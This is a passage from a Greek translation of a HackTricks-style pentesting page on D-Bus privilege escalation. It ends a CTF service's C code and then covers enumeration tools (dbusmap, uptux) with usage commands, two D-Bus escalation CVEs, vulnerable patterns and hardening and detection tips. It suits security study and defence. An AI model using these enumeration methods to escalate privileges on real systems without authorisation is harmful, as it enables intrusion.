                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>Βοηθητικά εργαλεία αυτοματοποιημένης απαρίθμησης (2023-2025)

Η χειροκίνητη απαρίθμηση μιας μεγάλης επιφάνειας επίθεσης D-Bus με τα `busctl`/`gdbus` γίνεται γρήγορα κουραστική. Δύο μικρά βοηθητικά εργαλεία FOSS, που κυκλοφόρησαν τα τελευταία χρόνια, μπορούν να επιταχύνουν τη διαδικασία σε επιχειρήσεις red-team ή CTF:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap («Nmap για D-Bus»)
* Δημιουργός: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* Γραμμένο σε C· ένα στατικό εκτελέσιμο αρχείο (<50 kB) που διατρέχει κάθε διαδρομή αντικειμένου, ανακτά το XML της `Introspect` και αντιστοιχίζει το αντικείμενο PID/UID στο οποίο ανήκει.<sup>[[5]](#references)</sup>
* Χρήσιμες επιλογές:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* Το εργαλείο επισημαίνει τα μη προστατευμένα γνωστά ονόματα με `!`, αποκαλύπτοντας αμέσως υπηρεσίες που μπορείτε να *καταλάβετε* (να αναλάβετε τον έλεγχό τους) ή κλήσεις μεθόδων στις οποίες έχετε πρόσβαση από ένα μη προνομιούχο κέλυφος.

### uptux.py
* Δημιουργός: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* Σενάριο αποκλειστικά σε Python, το οποίο αναζητά *εγγράψιμες* διαδρομές σε μονάδες systemd **και** αρχεία πολιτικής D-Bus με υπερβολικά χαλαρά δικαιώματα (π.χ. `send_destination="*"`).<sup>[[6]](#references)</sup>
* Γρήγορη χρήση:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* Η μονάδα D-Bus αναζητά στους παρακάτω καταλόγους και επισημαίνει κάθε υπηρεσία που μπορεί να πλαστοπροσωπηθεί ή να παραβιαστεί από έναν απλό χρήστη:
  * `/etc/dbus-1/system.d/` και `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (παρακάμψεις του προμηθευτή)

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>Σημαντικά σφάλματα κλιμάκωσης προνομίων D-Bus (2024-2025)

Η παρακολούθηση των CVE που δημοσιεύονται πρόσφατα βοηθά στον εντοπισμό παρόμοιων μη ασφαλών μοτίβων σε προσαρμοσμένο κώδικα. Δύο καλά πρόσφατα παραδείγματα είναι τα εξής:<sup>[[2]](#references)[[3]](#references)</sup>

| Έτος | CVE | Στοιχείο | Βασική αιτία | Μάθημα για την επιθετική ασφάλεια |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | Η υπηρεσία που εκτελούνταν ως root εξέθετε μια διεπαφή D-Bus την οποία μπορούσαν να αναδιαμορφώσουν μη προνομιούχοι χρήστες, ακόμη και φορτώνοντας συμπεριφορά μακροεντολών που ελεγχόταν από εισβολέα. | Αν ένας δαίμονας εκθέτει **διαχείριση συσκευών/προφίλ/ρυθμίσεων** στο δίαυλο συστήματος, αντιμετωπίστε τις εγγράψιμες ρυθμίσεις και τις λειτουργίες μακροεντολών ως primitives εκτέλεσης κώδικα, όχι απλώς ως «ρυθμίσεις». |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | Ένας διακομιστής μεσολάβησης συμβατότητας που εκτελούνταν ως root προωθούσε αιτήματα σε υπηρεσίες υποστήριξης χωρίς να διατηρεί το πλαίσιο ασφαλείας του αρχικού καλούντος, με αποτέλεσμα οι υπηρεσίες υποστήριξης να εμπιστεύονται τον διακομιστή μεσολάβησης ως UID 0. | Αντιμετωπίστε τις υπηρεσίες D-Bus **διακομιστή μεσολάβησης / γέφυρας / συμβατότητας** ως ξεχωριστή κατηγορία σφαλμάτων: αν προωθούν προνομιούχες κλήσεις, επαληθεύστε πώς μεταφέρεται στο σύστημα υποστήριξης το UID/πλαίσιο Polkit του καλούντος. |

Μοτίβα που πρέπει να προσέξετε:
1. Η υπηρεσία εκτελείται **ως root στο δίαυλο συστήματος**.
2. Είτε **δεν υπάρχει έλεγχος εξουσιοδότησης** είτε ο έλεγχος γίνεται για το **λάθος υποκείμενο**.
3. Η προσβάσιμη μέθοδος τελικά τροποποιεί την κατάσταση του συστήματος: εγκατάσταση πακέτων, αλλαγές χρηστών/ομάδων, ρυθμίσεις του φορτωτή εκκίνησης, ενημερώσεις προφίλ συσκευών, εγγραφές αρχείων ή άμεση εκτέλεση εντολών.

Χρησιμοποιήστε `dbusmap --enable-probes` ή χειροκίνητα `busctl call` για να επιβεβαιώσετε αν είναι προσβάσιμη μια μέθοδος και, στη συνέχεια, εξετάστε την XML πολιτική της υπηρεσίας και τις ενέργειες Polkit, για να κατανοήσετε **ποιο υποκείμενο** εξουσιοδοτείται στην πράξη.

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>Γρήγορες λύσεις για ενίσχυση ασφάλειας και ανίχνευση

* Αναζητήστε πολιτικές με δικαιώματα εγγραφής για όλους ή με ανοιχτές επιλογές *send/receive*:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* Απαιτήστε Polkit για επικίνδυνες μεθόδους – ακόμη και οι διακομιστές μεσολάβησης *root* θα πρέπει να περνούν το PID του *καλούντος* στο `polkit_authority_check_authorization_sync()` αντί για το δικό τους.
* Περιορίστε τα προνόμια σε βοηθητικές διεργασίες μακράς διάρκειας (χρησιμοποιήστε το `sd_pid_get_owner_uid()` για αλλαγή χώρων ονομάτων μετά τη σύνδεση στον δίαυλο).
* Αν δεν μπορείτε να αφαιρέσετε μια υπηρεσία, τουλάχιστον *περιορίστε την εμβέλειά της* σε μια αποκλειστική ομάδα Unix και περιορίστε την πρόσβαση στην πολιτική XML της.
* Ομάδα blue team: καταγράψτε τον δίαυλο συστήματος με το `busctl capture > /var/log/dbus_$(date +%F).pcapng` και εισαγάγετέ τον στο Wireshark για ανίχνευση ανωμαλιών.

---

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Κλιμάκωση προνομίων μέσω D-Bus του USBCreator στο Ubuntu Desktop](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: Η υπηρεσία D-Bus επιτρέπει τη διαμόρφωση από οποιονδήποτε μη προνομιούχο χρήστη](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: Παράκαμψη ελέγχου ταυτότητας στην υπηρεσία διακομιστή μεσολάβησης D-Bus του Deepin (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus - Βικιπαίδεια](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - «Nmap για D-Bus»](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - Τεκμηρίωση D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
